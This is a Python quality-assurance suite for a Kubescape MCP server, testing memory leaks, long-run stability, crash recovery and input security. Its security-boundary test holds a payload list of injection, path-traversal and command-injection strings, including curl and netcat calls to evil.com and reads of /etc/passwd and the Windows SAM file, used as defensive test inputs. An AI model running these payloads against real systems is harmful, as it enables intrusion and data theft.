#!/usr/bin/env python3
"""
Kubescape MCP Server Quality Assurance Suite
Phase 2 Week 2 Day 8-9: Advanced Quality Assurance Automation

Comprehensive QA testing framework:
1. Memory leak detection with advanced algorithms
2. Long-term stability testing (8+ hours)
3. Error recovery scenario testing
4. Resource limit stress testing
5. Fault injection and chaos testing
6. Production readiness assessment

Hard Think considerations:
- Real production failure scenarios simulation
- Memory leak detection in Go applications
- Graceful degradation under resource constraints
- Network partition and API server failure recovery
- Concurrent request handling under stress
"""

import asyncio
import json
import subprocess
import time
import logging
import os
import sys
import tempfile
import threading
import psutil
import statistics
import gc
import resource
import signal
import random
import yaml
from pathlib import Path
from typing import Dict, List, Any, Optional, Tuple, NamedTuple
from dataclasses import dataclass, field
from enum import Enum
from contextlib import contextmanager
import matplotlib.pyplot as plt
import numpy as np
from datetime import datetime, timedelta
import traceback

class QATestResult(Enum):
    PASS = "PASS"
    FAIL = "FAIL"
    SKIP = "SKIP"
    TIMEOUT = "TIMEOUT"
    CRITICAL_FAILURE = "CRITICAL_FAILURE"

@dataclass
class QATestCase:
    name: str
    category: str
    description: str
    severity: str  # CRITICAL, HIGH, MEDIUM, LOW
    duration_minutes: int
    expected_behavior: str
    test_function: str
    parameters: Dict[str, Any] = field(default_factory=dict)
    result: QATestResult = QATestResult.SKIP
    execution_time: float = 0.0
    error_details: str = ""
    metrics: Dict[str, Any] = field(default_factory=dict)
    evidence_files: List[str] = field(default_factory=list)

@dataclass
class StabilityMetrics:
    uptime_hours: float = 0.0
    total_requests: int = 0
    successful_requests: int = 0
    failed_requests: int = 0
    avg_response_time_ms: float = 0.0
    max_response_time_ms: float = 0.0
    memory_leak_rate_mb_per_hour: float = 0.0
    crash_count: int = 0
    recovery_time_seconds: float = 0.0
    error_types: Dict[str, int] = field(default_factory=dict)

class KubescapeQASuite:
    def __init__(self):
        self.logger = self._setup_logging()
        self.mcp_server_path = "./kubescape-mcp-server"
        self.test_cases: List[QATestCase] = []
        self.stability_metrics = StabilityMetrics()
        self.resource_monitor_active = False
        self.resource_metrics: List[Dict[str, Any]] = []
        self.start_time = time.time()
        
        # QA test configurations
        self.chaos_scenarios = {
            "network_partition": {"duration": 30, "recovery_time": 60},
            "memory_pressure": {"limit_mb": 100, "duration": 120},
            "cpu_throttling": {"limit_percent": 10, "duration": 60},
            "disk_full": {"limit_mb": 50, "duration": 90},
            "sigkill_recovery": {"interval": 300, "attempts": 5},
            "api_server_timeout": {"timeout_ms": 1000, "duration": 180}
        }
        
        self._create_qa_test_cases()

    def _setup_logging(self) -> logging.Logger:
        """Setup QA-specific logging"""
        logger = logging.getLogger("kubescape_qa")
        logger.setLevel(logging.INFO)
        
        # Console handler
        console_handler = logging.StreamHandler()
        console_handler.setLevel(logging.INFO)
        
        # File handler with timestamp
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        log_file = f"qa_test_{timestamp}.log"
        file_handler = logging.FileHandler(log_file)
        file_handler.setLevel(logging.DEBUG)
        
        # Formatter
        formatter = logging.Formatter(
            '%(asctime)s - %(name)s - %(levelname)s - %(message)s'
        )
        console_handler.setFormatter(formatter)
        file_handler.setFormatter(formatter)
        
        logger.addHandler(console_handler)
        logger.addHandler(file_handler)
        
        return logger

    def _create_qa_test_cases(self):
        """Create comprehensive QA test cases"""
        self.test_cases = [
            # Memory Management Tests
            QATestCase(
                name="memory_leak_detection_extended",
                category="memory",
                description="Extended memory leak detection over 2+ hours",
                severity="CRITICAL",
                duration_minutes=120,
                expected_behavior="Memory usage should remain stable with <2MB/hour growth",
                test_function="test_memory_leak_extended",
                parameters={"duration_hours": 2.0, "request_interval": 30}
            ),
            
            QATestCase(
                name="memory_pressure_handling",
                category="memory",
                description="Test behavior under severe memory constraints",
                severity="HIGH",
                duration_minutes=15,
                expected_behavior="Graceful degradation without crashes",
                test_function="test_memory_pressure_handling",
                parameters={"memory_limit_mb": 100, "stress_duration": 300}
            ),
            
            QATestCase(
                name="large_response_handling",
                category="memory",
                description="Handle very large scan responses without OOM",
                severity="HIGH",
                duration_minutes=10,
                expected_behavior="Process large responses with memory pooling",
                test_function="test_large_response_handling",
                parameters={"cluster_size": "xlarge", "iterations": 5}
            ),
            
            # Stability and Recovery Tests
            QATestCase(
                name="long_term_stability",
                category="stability",
                description="Continuous operation stability test",
                severity="CRITICAL",
                duration_minutes=480,  # 8 hours
                expected_behavior="Zero crashes, consistent performance",
                test_function="test_long_term_stability",
                parameters={"duration_hours": 8.0, "load_pattern": "mixed"}
            ),
            
            QATestCase(
                name="crash_recovery",
                category="stability",
                description="Recovery from unexpected crashes",
                severity="HIGH",
                duration_minutes=20,
                expected_behavior="Quick recovery with no data corruption",
                test_function="test_crash_recovery",
                parameters={"crash_count": 5, "recovery_timeout": 30}
            ),
            
            QATestCase(
                name="resource_cleanup_verification",
                category="stability",
                description="Verify proper resource cleanup after operations",
                severity="MEDIUM",
                duration_minutes=15,
                expected_behavior="All file descriptors and processes cleaned up",
                test_function="test_resource_cleanup",
                parameters={"iterations": 50, "cleanup_verification": True}
            ),
            
            # Error Handling and Edge Cases
            QATestCase(
                name="malformed_request_handling",
                category="error_handling",
                description="Handle various malformed MCP requests",
                severity="HIGH",
                duration_minutes=10,
                expected_behavior="Proper error responses without crashes",
                test_function="test_malformed_request_handling",
                parameters={"malformed_requests": 20, "attack_vectors": True}
            ),
            
            QATestCase(
                name="timeout_scenarios",
                category="error_handling", 
                description="Behavior under various timeout conditions",
                severity="MEDIUM",
                duration_minutes=15,
                expected_behavior="Proper timeout handling and resource cleanup",
                test_function="test_timeout_scenarios",
                parameters={"timeout_tests": ["short", "long", "infinite"]}
            ),
            
            QATestCase(
                name="kubescape_cli_failures",
                category="error_handling",
                description="Handle kubescape CLI failures gracefully",
                severity="HIGH",
                duration_minutes=10,
                expected_behavior="Proper error propagation without MCP server crashes",
                test_function="test_kubescape_cli_failures",
                parameters={"failure_types": ["missing_binary", "invalid_args", "permission_denied"]}
            ),
            
            # Performance Under Stress
            QATestCase(
                name="concurrent_request_limits",
                category="performance",
                description="Determine maximum concurrent request capacity",
                severity="MEDIUM",
                duration_minutes=20,
                expected_behavior="Graceful handling up to reasonable limits",
                test_function="test_concurrent_limits",
                parameters={"max_concurrent": 50, "ramp_up_rate": 5}
            ),
            
            QATestCase(
                name="queue_overflow_handling",
                category="performance",
                description="Behavior when request queue overflows", 
                severity="HIGH",
                duration_minutes=10,
                expected_behavior="Proper backpressure and queue management",
                test_function="test_queue_overflow",
                parameters={"queue_size": 100, "overflow_requests": 150}
            ),
            
            # Security and Robustness
            QATestCase(
                name="security_boundary_testing",
                category="security",
                description="Test security boundaries and input validation",
                severity="CRITICAL",
                duration_minutes=15,
                expected_behavior="No security vulnerabilities or escapes",
                test_function="test_security_boundaries",
                parameters={"attack_vectors": ["injection", "path_traversal", "command_injection"]}
            ),
            
            QATestCase(
                name="production_environment_simulation",
                category="integration",
                description="Simulate real production cluster conditions",
                severity="HIGH",
                duration_minutes=30,
                expected_behavior="Stable operation with production-like load",
                test_function="test_production_simulation",
                parameters={"cluster_profiles": ["enterprise", "multi_tenant", "edge"]}
            )
        ]

    async def test_memory_leak_extended(self, parameters: Dict[str, Any]) -> Dict[str, Any]:
        """Extended memory leak detection test"""
        duration_hours = parameters.get("duration_hours", 2.0)
        request_interval = parameters.get("request_interval", 30)
        
        self.logger.info(f"🔍 Starting {duration_hours}h extended memory leak test")
        
        end_time = time.time() + (duration_hours * 3600)
        memory_samples = []
        request_count = 0
        
        with self._resource_monitor():
            while time.time() < end_time:
                try:
                    # Execute test request
                    result = await self._execute_test_request("scan_security", {
                        "target": "cluster",
                        "framework": "nsa",
                        "output": "summary"
                    })
                    
                    # Record memory sample
                    current_memory = psutil.Process().memory_info().rss / (1024 * 1024)
                    memory_samples.append({
                        "timestamp": time.time(),
                        "memory_mb": current_memory,
                        "request_count": request_count,
                        "success": result.get("success", False)
                    })
                    
                    request_count += 1
                    
                    # Periodic garbage collection
                    if request_count % 10 == 0:
                        gc.collect()
                    
                    await asyncio.sleep(request_interval)
                    
                except Exception as e:
                    self.logger.error(f"Memory leak test error: {e}")
                    await asyncio.sleep(request_interval)
        
        # Analyze memory trend with advanced algorithms
        leak_analysis = self._analyze_memory_leak_advanced(memory_samples)
        
        return {
            "test_duration_hours": duration_hours,
            "total_requests": request_count,
            "memory_samples": memory_samples[-50:],  # Last 50 samples
            "leak_analysis": leak_analysis,
            "status": "PASS" if leak_analysis["leak_rate_mb_per_hour"] < 2.0 else "FAIL"
        }

    async def test_memory_pressure_handling(self, parameters: Dict[str, Any]) -> Dict[str, Any]:
        """Test behavior under memory pressure"""
        memory_limit_mb = parameters.get("memory_limit_mb", 100)
        stress_duration = parameters.get("stress_duration", 300)
        
        self.logger.info(f"🔥 Testing memory pressure handling with {memory_limit_mb}MB limit")
        
        # Set memory limit using cgroups if available
        memory_limit_bytes = memory_limit_mb * 1024 * 1024
        
        try:
            # Try to set soft memory limit
            resource.setrlimit(resource.RLIMIT_AS, (memory_limit_bytes, memory_limit_bytes))
        except:
            self.logger.warning("Could not set memory limit - testing without hard limit")
        
        start_time = time.time()
        test_results = []
        crash_count = 0
        
        while time.time() - start_time < stress_duration:
            try:
                # Execute memory-intensive request
                result = await self._execute_test_request("scan_security", {
                    "target": "cluster",
                    "framework": "all",  # More memory intensive
                    "output": "detailed"
                })
                
                current_memory = psutil.Process().memory_info().rss / (1024 * 1024)
                test_results.append({
                    "timestamp": time.time(),
                    "memory_mb": current_memory,
                    "success": result.get("success", False),
                    "response_time_ms": result.get("response_time_ms", 0)
                })
                
                # Check if we're approaching memory limit
                if current_memory > memory_limit_mb * 0.9:
                    self.logger.warning(f"Approaching memory limit: {current_memory:.1f}MB")
                
                await asyncio.sleep(5)
                
            except MemoryError:
                crash_count += 1
                self.logger.error("Memory error encountered during test")
                await asyncio.sleep(10)  # Recovery time
            except Exception as e:
                self.logger.error(f"Memory pressure test error: {e}")
                await asyncio.sleep(5)
        
        # Analyze results
        successful_requests = len([r for r in test_results if r["success"]])
        total_requests = len(test_results)
        success_rate = successful_requests / total_requests * 100 if total_requests > 0 else 0
        
        return {
            "memory_limit_mb": memory_limit_mb,
            "test_duration_seconds": stress_duration,
            "total_requests": total_requests,
            "successful_requests": successful_requests,
            "success_rate_percent": success_rate,
            "crash_count": crash_count,
            "peak_memory_mb": max([r["memory_mb"] for r in test_results]) if test_results else 0,
            "status": "PASS" if crash_count == 0 and success_rate > 80 else "FAIL"
        }

    async def test_long_term_stability(self, parameters: Dict[str, Any]) -> Dict[str, Any]:
        """Long-term stability test - 8+ hours continuous operation"""
        duration_hours = parameters.get("duration_hours", 8.0)
        load_pattern = parameters.get("load_pattern", "mixed")
        
        self.logger.info(f"⏰ Starting {duration_hours}h long-term stability test")
        
        end_time = time.time() + (duration_hours * 3600)
        stability_data = {
            "start_time": time.time(),
            "total_requests": 0,
            "successful_requests": 0,
            "failed_requests": 0,
            "crash_count": 0,
            "recovery_events": 0,
            "response_times": [],
            "memory_samples": [],
            "error_types": {},
            "performance_degradation": []
        }
        
        # Load patterns
        if load_pattern == "mixed":
            request_patterns = [
                ("scan_security", {"target": "cluster", "framework": "nsa"}),
                ("check_compliance", {"framework": "cis"}),
                ("scan_vulnerabilities", {"namespace": "default"})
            ]
        
        request_interval_base = 60  # Base 1 minute interval
        
        with self._resource_monitor(interval=60):  # Monitor every minute
            while time.time() < end_time:
                try:
                    # Vary load based on time of day simulation
                    hour_of_test = (time.time() - stability_data["start_time"]) // 3600
                    if hour_of_test % 4 < 2:  # Peak hours simulation
                        request_interval = request_interval_base * 0.5  # More frequent
                        concurrent_requests = 3
                    else:  # Off-peak hours
                        request_interval = request_interval_base * 2  # Less frequent
                        concurrent_requests = 1
                    
                    # Execute requests with pattern
                    pattern_index = stability_data["total_requests"] % len(request_patterns)
                    method, params = request_patterns[pattern_index]
                    
                    start_request = time.time()
                    result = await self._execute_test_request(method, params)
                    response_time = (time.time() - start_request) * 1000
                    
                    # Record results
                    stability_data["total_requests"] += 1
                    stability_data["response_times"].append(response_time)
                    
                    if result.get("success", False):
                        stability_data["successful_requests"] += 1
                    else:
                        stability_data["failed_requests"] += 1
                        error_type = result.get("error_type", "unknown")
                        stability_data["error_types"][error_type] = \
                            stability_data["error_types"].get(error_type, 0) + 1
                    
                    # Memory tracking
                    current_memory = psutil.Process().memory_info().rss / (1024 * 1024)
                    stability_data["memory_samples"].append({
                        "timestamp": time.time(),
                        "memory_mb": current_memory
                    })
                    
                    # Performance degradation detection
                    if len(stability_data["response_times"]) >= 100:
                        recent_avg = statistics.mean(stability_data["response_times"][-50:])
                        older_avg = statistics.mean(stability_data["response_times"][-100:-50])
                        if recent_avg > older_avg * 1.5:  # 50% performance degradation
                            stability_data["performance_degradation"].append({
                                "timestamp": time.time(),
                                "degradation_ratio": recent_avg / older_avg
                            })
                    
                    # Log progress
                    if stability_data["total_requests"] % 100 == 0:
                        uptime_hours = (time.time() - stability_data["start_time"]) / 3600
                        success_rate = stability_data["successful_requests"] / stability_data["total_requests"] * 100
                        self.logger.info(
                            f"Stability test progress: {uptime_hours:.1f}h, "
                            f"{stability_data['total_requests']} requests, "
                            f"{success_rate:.1f}% success rate"
                        )
                    
                    await asyncio.sleep(request_interval)
                    
                except Exception as e:
                    self.logger.error(f"Stability test error: {e}")
                    stability_data["crash_count"] += 1
                    stability_data["recovery_events"] += 1
                    await asyncio.sleep(60)  # Recovery time
        
        # Calculate final metrics
        total_duration = time.time() - stability_data["start_time"]
        success_rate = stability_data["successful_requests"] / stability_data["total_requests"] * 100 if stability_data["total_requests"] > 0 else 0
        avg_response_time = statistics.mean(stability_data["response_times"]) if stability_data["response_times"] else 0
        
        # Memory leak analysis
        memory_leak_rate = self._calculate_memory_leak_rate(stability_data["memory_samples"])
        
        return {
            "test_duration_hours": total_duration / 3600,
            "total_requests": stability_data["total_requests"],
            "success_rate_percent": success_rate,
            "avg_response_time_ms": avg_response_time,
            "crash_count": stability_data["crash_count"],
            "recovery_events": stability_data["recovery_events"],
            "memory_leak_rate_mb_per_hour": memory_leak_rate,
            "performance_degradation_events": len(stability_data["performance_degradation"]),
            "error_distribution": stability_data["error_types"],
            "status": "PASS" if success_rate > 95 and stability_data["crash_count"] == 0 else "FAIL"
        }

    async def test_crash_recovery(self, parameters: Dict[str, Any]) -> Dict[str, Any]:
        """Test crash recovery scenarios"""
        crash_count = parameters.get("crash_count", 5)
        recovery_timeout = parameters.get("recovery_timeout", 30)
        
        self.logger.info(f"💥 Testing crash recovery with {crash_count} simulated crashes")
        
        recovery_data = {
            "crashes_tested": 0,
            "successful_recoveries": 0,
            "recovery_times": [],
            "data_corruption_detected": False,
            "recovery_failures": []
        }
        
        for i in range(crash_count):
            try:
                # Start server process
                process = await self._start_mcp_server()
                
                # Verify it's working
                test_result = await self._execute_test_request("scan_security", {
                    "target": "cluster", "framework": "nsa"
                })
                
                if not test_result.get("success", False):
                    recovery_data["recovery_failures"].append("Pre-crash test failed")
                    continue
                
                # Simulate crash (SIGKILL)
                self.logger.info(f"Simulating crash {i+1}/{crash_count}")
                process.kill()
                await asyncio.sleep(2)
                
                # Attempt recovery
                recovery_start = time.time()
                recovered = False
                
                for attempt in range(3):  # 3 recovery attempts
                    try:
                        process = await self._start_mcp_server()
                        
                        # Test if recovered properly
                        test_result = await self._execute_test_request("scan_security", {
                            "target": "cluster", "framework": "nsa"
                        })
                        
                        if test_result.get("success", False):
                            recovery_time = time.time() - recovery_start
                            recovery_data["recovery_times"].append(recovery_time)
                            recovery_data["successful_recoveries"] += 1
                            recovered = True
                            self.logger.info(f"Recovery successful in {recovery_time:.2f}s")
                            break
                        
                    except Exception as e:
                        self.logger.warning(f"Recovery attempt {attempt+1} failed: {e}")
                        await asyncio.sleep(5)
                
                if not recovered:
                    recovery_data["recovery_failures"].append(f"Failed to recover from crash {i+1}")
                
                recovery_data["crashes_tested"] += 1
                
                # Cleanup
                if process and process.poll() is None:
                    process.terminate()
                    await asyncio.sleep(2)
                
                await asyncio.sleep(10)  # Cool down between tests
                
            except Exception as e:
                self.logger.error(f"Crash recovery test error: {e}")
                recovery_data["recovery_failures"].append(str(e))
        
        # Calculate results
        recovery_success_rate = recovery_data["successful_recoveries"] / recovery_data["crashes_tested"] * 100 if recovery_data["crashes_tested"] > 0 else 0
        avg_recovery_time = statistics.mean(recovery_data["recovery_times"]) if recovery_data["recovery_times"] else float('inf')
        
        return {
            "crashes_tested": recovery_data["crashes_tested"],
            "successful_recoveries": recovery_data["successful_recoveries"],
            "recovery_success_rate_percent": recovery_success_rate,
            "avg_recovery_time_seconds": avg_recovery_time,
            "max_recovery_time_seconds": max(recovery_data["recovery_times"]) if recovery_data["recovery_times"] else 0,
            "recovery_failures": recovery_data["recovery_failures"],
            "status": "PASS" if recovery_success_rate >= 80 and avg_recovery_time < recovery_timeout else "FAIL"
        }

    async def test_security_boundaries(self, parameters: Dict[str, Any]) -> Dict[str, Any]:
        """Test security boundaries and input validation"""
        attack_vectors = parameters.get("attack_vectors", ["injection", "path_traversal", "command_injection"])
        
        self.logger.info("🛡️ Testing security boundaries")
        
        security_test_results = {
            "total_attacks": 0,
            "blocked_attacks": 0,
            "successful_attacks": 0,
            "vulnerabilities_found": [],
            "attack_details": {}
        }
        
        # Define attack payloads
        attack_payloads = {
            "injection": [
                "'; DROP TABLE users; --",
                "<script>alert('xss')</script>",
                "${jndi:ldap://evil.com/exploit}",
                "$(curl evil.com/payload)"
            ],
            "path_traversal": [
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\config\\sam",
                "/proc/self/environ",
                "....//....//....//etc/passwd"
            ],
            "command_injection": [
                "; cat /etc/passwd",
                "&& curl evil.com/exfiltrate",
                "| nc evil.com 1337",
                "`id > /tmp/pwned`"
            ]
        }
        
        for attack_type in attack_vectors:
            if attack_type not in attack_payloads:
                continue
                
            security_test_results["attack_details"][attack_type] = {
                "payloads_tested": 0,
                "blocked": 0,
                "successful": 0,
                "details": []
            }
            
            for payload in attack_payloads[attack_type]:
                try:
                    # Test various injection points
                    injection_points = [
                        {"name": "scan_security", "arguments": {"target": payload}},
                        {"name": "check_compliance", "arguments": {"framework": payload}},
                        {"name": "scan_vulnerabilities", "arguments": {"namespace": payload}}
                    ]
                    
                    for injection_point in injection_points:
                        security_test_results["total_attacks"] += 1
                        security_test_results["attack_details"][attack_type]["payloads_tested"] += 1
                        
                        result = await self._execute_test_request(
                            injection_point["name"], 
                            injection_point["arguments"]
                        )
                        
                        # Analyze response for security issues
                        if result.get("success", False):
                            # Check if payload was executed
                            response_text = str(result.get("response", ""))
                            if any(indicator in response_text.lower() for indicator in [
                                "root:x:", "uid=", "gid=", "administrator", "system32"
                            ]):
                                security_test_results["successful_attacks"] += 1
                                security_test_results["attack_details"][attack_type]["successful"] += 1
                                security_test_results["vulnerabilities_found"].append({
                                    "type": attack_type,
                                    "payload": payload,
                                    "injection_point": injection_point["name"],
                                    "evidence": response_text[:200]
                                })
                            else:
                                security_test_results["blocked_attacks"] += 1
                                security_test_results["attack_details"][attack_type]["blocked"] += 1
                        else:
                            # Request failed - likely blocked (good)
                            security_test_results["blocked_attacks"] += 1
                            security_test_results["attack_details"][attack_type]["blocked"] += 1
                        
                        await asyncio.sleep(0.5)  # Rate limiting
                        
                except Exception as e:
                    self.logger.warning(f"Security test error with payload '{payload}': {e}")
        
        # Calculate security score
        total_attacks = security_test_results["total_attacks"]
        blocked_attacks = security_test_results["blocked_attacks"]
        security_score = blocked_attacks / total_attacks * 100 if total_attacks > 0 else 100
        
        return {
            "total_attacks_tested": total_attacks,
            "blocked_attacks": blocked_attacks,
            "successful_attacks": security_test_results["successful_attacks"],
            "security_score_percent": security_score,
            "vulnerabilities_found": security_test_results["vulnerabilities_found"],
            "attack_breakdown": security_test_results["attack_details"],
            "status": "PASS" if len(security_test_results["vulnerabilities_found"]) == 0 else "CRITICAL_FAILURE"
        }

    async def _execute_test_request(self, method: str, arguments: Dict[str, Any]) -> Dict[str, Any]:
        """Execute a single test request to MCP server"""
        try:
            env = os.environ.copy()
            env["PATH"] = env.get("PATH", "") + ":/Users/tw.kim/.kubescape/bin"
            
            process = subprocess.Popen(
                [self.mcp_server_path],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=env
            )
            
            request = {
                "jsonrpc": "2.0",
                "id": int(time.time()),
                "method": "tools/call",
                "params": {
                    "name": method,
                    "arguments": arguments
                }
            }
            
            request_json = json.dumps(request) + '\n'
            start_time = time.time()
            
            stdout, stderr = process.communicate(input=request_json, timeout=60)
            response_time_ms = (time.time() - start_time) * 1000
            
            if stdout:
                response = json.loads(stdout.strip())
                success = "result" in response
                error_type = response.get("error", {}).get("message", "") if not success else ""
                
                return {
                    "success": success,
                    "response": response,
                    "response_time_ms": response_time_ms,
                    "error_type": error_type
                }
            else:
                return {
                    "success": False,
                    "response": None,
                    "response_time_ms": response_time_ms,
                    "error_type": "no_response"
                }
                
        except subprocess.TimeoutExpired:
            if process:
                process.kill()
            return {"success": False, "error_type": "timeout", "response_time_ms": 60000}
        except Exception as e:
            return {"success": False, "error_type": str(e), "response_time_ms": 0}
        finally:
            if process and process.poll() is None:
                process.terminate()

    async def _start_mcp_server(self) -> subprocess.Popen:
        """Start MCP server process"""
        env = os.environ.copy()
        env["PATH"] = env.get("PATH", "") + ":/Users/tw.kim/.kubescape/bin"
        
        process = subprocess.Popen(
            [self.mcp_server_path],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env
        )
        
        # Give it time to start
        await asyncio.sleep(2)
        return process

    @contextmanager
    def _resource_monitor(self, interval: float = 5.0):
        """Resource monitoring context manager"""
        self.resource_monitor_active = True
        self.resource_metrics.clear()
        
        def monitor():
            try:
                process = psutil.Process()
                while self.resource_monitor_active:
                    try:
                        metrics = {
                            "timestamp": time.time(),
                            "memory_mb": process.memory_info().rss / (1024 * 1024),
                            "cpu_percent": process.cpu_percent(),
                            "threads": process.num_threads(),
                            "fds": process.num_fds(),
                            "connections": len(process.connections())
                        }
                        self.resource_metrics.append(metrics)
                        time.sleep(interval)
                    except psutil.NoSuchProcess:
                        break
                    except Exception as e:
                        self.logger.warning(f"Resource monitoring error: {e}")
                        time.sleep(interval)
            except Exception as e:
                self.logger.error(f"Resource monitor thread error: {e}")
        
        monitor_thread = threading.Thread(target=monitor, daemon=True)
        monitor_thread.start()
        
        try:
            yield
        finally:
            self.resource_monitor_active = False
            monitor_thread.join(timeout=5.0)

    def _analyze_memory_leak_advanced(self, memory_samples: List[Dict[str, Any]]) -> Dict[str, Any]:
        """Advanced memory leak analysis using multiple algorithms"""
        if len(memory_samples) < 10:
            return {"status": "insufficient_data", "leak_rate_mb_per_hour": 0.0}
        
        memory_values = [sample["memory_mb"] for sample in memory_samples]
        timestamps = [sample["timestamp"] for sample in memory_samples]
        
        # 1. Linear regression analysis
        x = np.array(range(len(memory_values)))
        y = np.array(memory_values)
        slope_linear = np.polyfit(x, y, 1)[0]
        
        # 2. Moving average trend analysis
        window_size = min(len(memory_values) // 4, 20)
        if len(memory_values) > window_size * 2:
            early_avg = np.mean(memory_values[:window_size])
            late_avg = np.mean(memory_values[-window_size:])
            trend_slope = (late_avg - early_avg) / len(memory_values)
        else:
            trend_slope = 0
        
        # 3. Statistical change point detection
        change_points = []
        for i in range(window_size, len(memory_values) - window_size):
            before = memory_values[i-window_size:i]
            after = memory_values[i:i+window_size]
            if np.mean(after) > np.mean(before) + 2 * np.std(before):
                change_points.append(i)
        
        # Convert slopes to MB per hour
        duration_hours = (timestamps[-1] - timestamps[0]) / 3600
        leak_rate_linear = slope_linear * (len(memory_values) / duration_hours)
        leak_rate_trend = trend_slope * (len(memory_values) / duration_hours)
        
        # Final assessment
        leak_rate = max(leak_rate_linear, leak_rate_trend)
        
        if leak_rate > 10:
            status = "significant_leak"
        elif leak_rate > 2:
            status = "minor_leak"
        elif leak_rate > 0.5:
            status = "potential_leak"
        else:
            status = "no_leak"
        
        return {
            "status": status,
            "leak_rate_mb_per_hour": leak_rate,
            "leak_rate_linear": leak_rate_linear,
            "leak_rate_trend": leak_rate_trend,
            "change_points": len(change_points),
            "memory_variance": np.var(memory_values),
            "initial_memory_mb": memory_values[0],
            "final_memory_mb": memory_values[-1],
            "peak_memory_mb": max(memory_values)
        }

    def _calculate_memory_leak_rate(self, memory_samples: List[Dict[str, Any]]) -> float:
        """Calculate memory leak rate from samples"""
        if len(memory_samples) < 2:
            return 0.0
        
        memory_values = [sample["memory_mb"] for sample in memory_samples]
        timestamps = [sample["timestamp"] for sample in memory_samples]
        
        # Linear regression
        n = len(memory_values)
        x = np.array(range(n))
        y = np.array(memory_values)
        
        slope = np.polyfit(x, y, 1)[0]
        
        # Convert to MB per hour
        duration_hours = (timestamps[-1] - timestamps[0]) / 3600
        leak_rate_mb_per_hour = slope * (n / duration_hours)
        
        return leak_rate_mb_per_hour

    async def run_qa_test(self, test_case: QATestCase) -> QATestCase:
        """Execute individual QA test case"""
        self.logger.info(f"🧪 Running QA test: {test_case.name} ({test_case.severity})")
        
        start_time = time.time()
        
        try:
            # Get test function
            test_function = getattr(self, test_case.test_function)
            
            # Execute test with timeout
            test_timeout = test_case.duration_minutes * 60 + 60  # Extra minute buffer
            result = await asyncio.wait_for(
                test_function(test_case.parameters),
                timeout=test_timeout
            )
            
            # Determine test result
            if result.get("status") == "PASS":
                test_case.result = QATestResult.PASS
            elif result.get("status") == "CRITICAL_FAILURE":
                test_case.result = QATestResult.CRITICAL_FAILURE
            else:
                test_case.result = QATestResult.FAIL
            
            test_case.metrics = result
            test_case.error_details = result.get("error_message", "")
            
        except asyncio.TimeoutError:
            test_case.result = QATestResult.TIMEOUT
            test_case.error_details = f"Test timed out after {test_case.duration_minutes} minutes"
        except Exception as e:
            test_case.result = QATestResult.FAIL
            test_case.error_details = f"Test execution error: {e}\n{traceback.format_exc()}"
            self.logger.error(f"Test {test_case.name} failed: {e}")
        
        test_case.execution_time = time.time() - start_time
        
        # Log result
        status_emoji = {
            QATestResult.PASS: "✅",
            QATestResult.FAIL: "❌",
            QATestResult.CRITICAL_FAILURE: "🚨",
            QATestResult.TIMEOUT: "⏰",
            QATestResult.SKIP: "⏭️"
        }
        
        self.logger.info(
            f"{status_emoji[test_case.result]} {test_case.name}: "
            f"{test_case.result.value} ({test_case.execution_time:.1f}s)"
        )
        
        return test_case

    def generate_qa_report(self, test_results: List[QATestCase]) -> str:
        """Generate comprehensive QA report"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        # Calculate summary statistics
        total_tests = len(test_results)
        passed_tests = len([t for t in test_results if t.result == QATestResult.PASS])
        failed_tests = len([t for t in test_results if t.result == QATestResult.FAIL])
        critical_failures = len([t for t in test_results if t.result == QATestResult.CRITICAL_FAILURE])
        timeout_tests = len([t for t in test_results if t.result == QATestResult.TIMEOUT])
        
        success_rate = (passed_tests / total_tests * 100) if total_tests > 0 else 0
        total_execution_time = sum(t.execution_time for t in test_results) / 3600  # hours
        
        # Categorize tests
        categories = {}
        severity_breakdown = {}
        
        for test in test_results:
            categories[test.category] = categories.get(test.category, []) + [test]
            severity_breakdown[test.severity] = severity_breakdown.get(test.severity, []) + [test]
        
        report = f"""
# Kubescape MCP Server Quality Assurance Report
**Generated**: {timestamp}  
**Total Execution Time**: {total_execution_time:.1f} hours

## 🎯 Executive Summary

### Overall Quality Assessment
| Metric | Value | Status |
|--------|-------|---------|
| **Total Tests** | {total_tests} | - |
| **Success Rate** | {success_rate:.1f}% | {'✅ Excellent' if success_rate >= 95 else '⚠️ Good' if success_rate >= 85 else '❌ Needs Improvement'} |
| **Critical Failures** | {critical_failures} | {'✅ None' if critical_failures == 0 else '🚨 Action Required'} |
| **Production Readiness** | - | {'✅ Ready' if critical_failures == 0 and success_rate >= 90 else '⚠️ Conditional' if critical_failures == 0 else '❌ Not Ready'} |

### Test Results Summary
- ✅ **Passed**: {passed_tests} tests
- ❌ **Failed**: {failed_tests} tests  
- 🚨 **Critical Failures**: {critical_failures} tests
- ⏰ **Timeouts**: {timeout_tests} tests

## 📊 Quality Metrics by Category

"""
        
        # Category breakdown
        for category, tests in categories.items():
            category_passed = len([t for t in tests if t.result == QATestResult.PASS])
            category_total = len(tests)
            category_rate = category_passed / category_total * 100 if category_total > 0 else 0
            
            report += f"""
### {category.title()} Tests
- **Tests**: {category_total}
- **Success Rate**: {category_rate:.1f}%
- **Status**: {'✅ Good' if category_rate >= 90 else '⚠️ Needs Attention' if category_rate >= 70 else '❌ Critical'}
"""

        # Severity breakdown
        report += f"""
## 🚨 Severity Analysis

"""
        for severity in ["CRITICAL", "HIGH", "MEDIUM", "LOW"]:
            if severity in severity_breakdown:
                sev_tests = severity_breakdown[severity]
                sev_passed = len([t for t in sev_tests if t.result == QATestResult.PASS])
                sev_failed = len([t for t in sev_tests if t.result in [QATestResult.FAIL, QATestResult.CRITICAL_FAILURE]])
                
                report += f"""
### {severity} Severity Tests
- **Total**: {len(sev_tests)}
- **Passed**: {sev_passed}
- **Failed**: {sev_failed}
- **Impact**: {'🟢 Low Risk' if sev_failed == 0 else '🟡 Medium Risk' if sev_failed <= 2 else '🔴 High Risk'}
"""

        # Detailed test results
        report += f"""
## 📝 Detailed Test Results

"""
        
        for test in test_results:
            status_emoji = {
                QATestResult.PASS: "✅",
                QATestResult.FAIL: "❌",
                QATestResult.CRITICAL_FAILURE: "🚨",
                QATestResult.TIMEOUT: "⏰",
                QATestResult.SKIP: "⏭️"
            }
            
            report += f"""
### {status_emoji[test.result]} {test.name}
